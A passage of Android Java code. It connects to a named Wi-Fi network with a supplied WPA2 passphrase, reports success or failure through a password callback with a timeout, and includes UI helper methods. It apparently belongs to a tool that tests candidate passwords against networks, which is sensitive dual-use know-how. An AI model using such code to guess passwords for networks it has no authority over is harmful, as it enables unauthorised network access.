                        String cur = wi.getSSID() != null ? wi.getSSID().replace("\"", "") : "";
                        if (cur.equals(targetSSID)) {
                            try { Thread.sleep(300); } catch (InterruptedException ignored2) {}
                            connected = true; break;
                        }
                    }
                } catch (Exception ignored) {}
            }

            final boolean result = connected;
            wifiManager.removeNetwork(netId);
            wifiManager.reconnect();
            handler.post(() -> cb.onResult(result));
        }).start();
    }

    @SuppressWarnings("NewApi")
    private void trySpecifier(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
            activeCallback = null;
        }

        WifiNetworkSpecifier spec = new WifiNetworkSpecifier.Builder()
                .setSsid(ssid).setWpa2Passphrase(pass).build();
        NetworkRequest req = new NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .setNetworkSpecifier(spec).build();

        final boolean[] done = {false};
        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override public void onAvailable(Network n) {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(true);
            }
            @Override public void onUnavailable() {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        };

        try { connManager.requestNetwork(req, activeCallback); }
        catch (Exception e) { cb.onResult(false); return; }

        handler.postDelayed(() -> {
            if (!done[0]) {
                done[0] = true;
                try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        }, 5000);
    }

    // ═══════════════════════════════════════════════════════════
    //  UI HELPERS
    // ═══════════════════════════════════════════════════════════

    private TextView label(String text, int sp, int color, boolean bold) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, sp);
        tv.setTextColor(color);
        if (bold) tv.setTypeface(Typeface.DEFAULT_BOLD);
        return tv;
    }

    private LinearLayout vStack() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        return ll;
    }

    private LinearLayout hStack() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.HORIZONTAL);
        return ll;
    }

    private GradientDrawable roundRect(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.RECTANGLE);
        d.setColor(color);
        d.setCornerRadius(radius);
        return d;
    }

    private GradientDrawable pill(int color, int radius) {
        return roundRect(color, radius);
    }

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private LinearLayout.LayoutParams matchWrap() {
        return new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams wrapWrap() {
        return new LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams lp(int w, int h) {
        return new LinearLayout.LayoutParams(w, h);
    }

    private FrameLayout.LayoutParams frameFill() {
        return new FrameLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT);
    }

    @Override
    protected void onResume() {
        super.onResume();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopRequested = true;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
        }
    }
}
